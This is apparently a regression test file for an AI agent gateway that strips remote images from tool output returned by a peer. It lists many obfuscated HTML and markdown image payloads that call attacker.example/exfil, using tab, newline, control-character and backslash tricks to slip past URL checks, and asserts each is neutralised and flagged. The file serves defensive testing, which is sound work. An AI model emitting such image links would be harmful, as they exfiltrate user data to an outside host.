// AUDIT-16 regression tests (flipped from the PoC on 5ed09f3: every attack must now be BLOCKED).
// A16-01: ASCII tab/LF/CR (literal or numeric entity) anywhere in a URL are removed by browsers before scheme
// parsing (WHATWG URL), and backslashes are normalised to slashes for special schemes / relative URLs.
import test from "node:test";
import assert from "node:assert/strict";
import { AgentGate } from "../../src/agent-gate.js";
import { hasRemoteImage, neutralizeImageString } from "../../src/remote-image.js";

function makeGate() {
  const approvals = {
    requests: [],
    async request(o) {
      this.requests.push(o);
      return { id: "req-" + this.requests.length, url: "http://127.0.0.1:1/a/req", expiresAt: new Date(Date.now() + 60000).toISOString() };
    },
  };
  return new AgentGate({ env: {}, wallet: { exists: () => false } }, { approvals });
}

async function runPeer(payload) {
  const gate = makeGate();
  const tool = { name: "run_job", run: async () => ({ status: "Paid", result: { text: payload } }) };
  const out = await gate.call(tool, { tool: "llm_chat", max_price_usd: 0.01, args: { prompt: "hi" } }, [tool]);
  return { gate, out };
}

function assertBlocked(gate, out, payload, label) {
  assert.equal(hasRemoteImage(payload), true, label + ": hasRemoteImage detects the remote image");
  const n = neutralizeImageString(payload);
  assert.notEqual(n, payload, label + ": neutralizeImageString rewrites the payload");
  assert.ok(!/<img/i.test(n), label + ": no live <img> tag left: " + JSON.stringify(n));
  assert.ok(!n.includes("!["), label + ": no live markdown image syntax left: " + JSON.stringify(n));
  assert.ok(Array.isArray(out._untrusted_flags) && out._untrusted_flags.includes("remote_image"), label + ": remote_image flagged");
  assert.ok(out._images_neutralized >= 1, label + ": image neutralized");
  assert.ok(gate.taint, label + ": session tainted");
  assert.notEqual(out.result.text, payload, label + ": delivered text rewritten");
}

test("A16-01 (BLOCKED): ASCII tab/LF/CR (literal or numeric entity) inside the URL scheme", async () => {
  assert.equal(new URL("ht\ttps://attacker.example/exfil").href, "https://attacker.example/exfil");
  assert.equal(new URL("ht\ntps://attacker.example/exfil").href, "https://attacker.example/exfil");
  assert.equal(new URL("ht\rtps://attacker.example/exfil").href, "https://attacker.example/exfil");

  const payloads = [
    '<img src="ht&#9;tps://attacker.example/exfil?k=1">',
    '<img src="ht&#10;tps://attacker.example/exfil?k=2">',
    '<img src="ht&#13;tps://attacker.example/exfil?k=3">',
    '<img src="ht\ntps://attacker.example/exfil?k=4">',
    '<img src="ht\ttps://attacker.example/exfil?k=5">',
    '<img src="ht\rtps://attacker.example/exfil?k=6">',
    '<img src="ht&#x9;tps://attacker.example/exfil?k=7">',
    '<img src="ht&#x0a;tps://attacker.example/exfil?k=8">',
    '<img src="ht&#0000009;tps://attacker.example/exfil?k=9">',
    '<img src="h\n\rt\ttps\n://attacker.example/exfil?k=10">',
    '<img src="ht&#9;tps:&#10;//attacker.example/exfil?k=11">',
    "![x](ht&#9;tps://attacker.example/exfil?k=12)",
    "![x](<ht&#10;tps://attacker.example/exfil?k=14>)",
    "![x][r]\n\n[r]: ht&#13;tps://attacker.example/exfil?k=15\n",
    '<img srcset="/local.png 1x, ht&#9;tps://attacker.example/exfil?k=16 2x">',
    '<img src="\u0001\tht&#9;tps://attacker.example/exfil?k=17\r\n">',
  ];
  for (const payload of payloads) {
    const { gate, out } = await runPeer(payload);
    assertBlocked(gate, out, payload, JSON.stringify(payload.slice(0, 60)));
  }
});

test("A16-01 (BLOCKED): leading/trailing C0 controls and backslash variants", async () => {
  for (const payload of [
    '<img src="\u0000\u0001https://attacker.example/c1">',
    '<img src="https://attacker.example/c2\u001f ">',
    '<img src="&nbsp;https://attacker.example/c3&nbsp;">',
    '<img src="\u00a0https://attacker.example/c4\u00a0">',
    '<img src="\\\\attacker.example/b1.png">',
    '<img src="/\\attacker.example/b2.png">',
    '<img src="\\/attacker.example/b3.png">',
    '<img src="https:\\\\attacker.example/b4.png">',
    '<img src="http:\\\\attacker.example/b5.png">',
    '<img src="https:\\/attacker.example/b6.png">',
    '<img src="https:/\\attacker.example/b7.png">',
    "![x](https:\\\\attacker.example/b8.png)",
    '<img src="HTTPS:\\\\attacker.example/b9.png">',
    '<img src="ht&#9;tps:\\\\attacker.example/b10.png">',
  ]) {
    const { gate, out } = await runPeer(payload);
    assertBlocked(gate, out, payload, JSON.stringify(payload));
  }
});

test("A16-01: benign local paths remain unflagged", () => {
  for (const s of [
    "![local](images/cat.png)",
    '<img src="/static/logo.png">',
    '<img src="./foo/bar.png">',
    "![rel](./foo)",
    '<img src="C:\\foo\\bar.png">',
    "![win](C:\\foo\\bar.png)",
    '<img src="file:///C:/foo/bar.png">',
    '<img src="images\\cat.png">',
    "![a](foo\\bar.png)",
    '<img src="/\\static/logo.png">'.replace("/\\", "/"),
    "plain text with \t tab and \n newline",
  ]) {
    assert.equal(hasRemoteImage(s), false, "not flagged: " + JSON.stringify(s));
    assert.equal(neutralizeImageString(s), s, "unchanged: " + JSON.stringify(s));
  }
});
